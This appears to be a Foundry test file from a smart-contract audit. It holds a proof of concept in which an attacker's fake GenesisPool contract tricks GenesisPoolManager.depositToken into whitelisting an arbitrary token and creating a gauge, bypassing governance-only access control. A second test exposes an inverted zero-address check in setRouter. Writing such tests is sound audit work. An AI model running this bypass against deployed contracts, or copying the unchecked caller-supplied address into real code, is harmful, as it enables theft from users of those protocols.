// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "forge-std/Test.sol";
import {GenesisPoolManager} from "contracts/GenesisPoolManager.sol";
import {TokenHandler} from "contracts/TokenHandler.sol";
import {CustomToken} from "contracts/CustomToken.sol";
import {IGenesisPoolBase} from "contracts/interfaces/IGenesisPoolBase.sol";

/// registry: only the GenesisPoolManager holds GENESIS_MANAGER; nobody else has any role
contract RegistryA5 {
    address public gpm;
    function set(address g) external { gpm = g; }
    function hasRole(bytes memory role, address caller) external view returns (bool) {
        return keccak256(role) == keccak256("GENESIS_MANAGER") && caller == gpm;
    }
}

contract GaugeManagerSpyA5 {
    address public lastPool;
    function createGauge(address _pool, uint256) external returns (address, address, address) {
        lastPool = _pool;
        return (address(0x6A06E), address(0x1B), address(0xEB));
    }
}

/// attacker contract posing as a GenesisPool
contract FakeGenesisPoolA5 is IGenesisPoolBase {
    address token; address pairAddr;
    constructor(address t, address p) { token = t; pairAddr = p; }
    function depositToken(address, uint256) external pure returns (bool) { return true; }
    function getGenesisInfo() external view returns (GenesisInfo memory gi) { gi.nativeToken = token; }
    function getLiquidityPoolInfo() external view returns (LiquidityPool memory lp) { lp.pairAddress = pairAddr; }
    function transferIncentives(address, address, address) external {}
}

/// A-05: GenesisPoolManager.depositToken trusts a caller-supplied genesisPool address.
contract A05_FakeGenesisPoolWhitelist is Test {
    GenesisPoolManager gpm;
    TokenHandler th;
    GaugeManagerSpyA5 gmSpy;
    address attacker = address(0xBAD);

    function setUp() public {
        RegistryA5 reg = new RegistryA5();
        th = new TokenHandler(address(reg));
        gmSpy = new GaugeManagerSpyA5();
        gpm = new GenesisPoolManager();
        gpm.initialize(address(1), address(1), address(reg), address(gmSpy), address(1), address(1), address(1), address(th));
        reg.set(address(gpm));
    }

    function test_A05_outsiderWhitelistsArbitraryTokenAndCreatesGauge() public {
        vm.startPrank(attacker);
        CustomToken junk = new CustomToken("JUNK", "JUNK", 1_000_000);
        // direct whitelisting is refused
        vm.expectRevert(bytes("GOVERNANCE GENESIS_MANAGER"));
        th.whitelistToken(address(junk));

        FakeGenesisPoolA5 fake = new FakeGenesisPoolA5(address(junk), address(0xFA11));
        gpm.depositToken(address(fake), 1);
        vm.stopPrank();

        assertTrue(th.isWhitelisted(address(junk)), "governance-only whitelist bypassed");
        assertEq(gmSpy.lastPool(), address(0xFA11), "GaugeManager.createGauge called for attacker-chosen pool");
    }

    /// seen-low: GenesisPoolManager.setRouter has an inverted zero-address check
    function test_seenLow_setRouterInverted() public {
        vm.expectRevert(bytes("ZA"));
        gpm.setRouter(address(0xA0));
        gpm.setRouter(address(0)); // only the zero address is accepted
        assertEq(gpm.router(), address(0));
    }
}
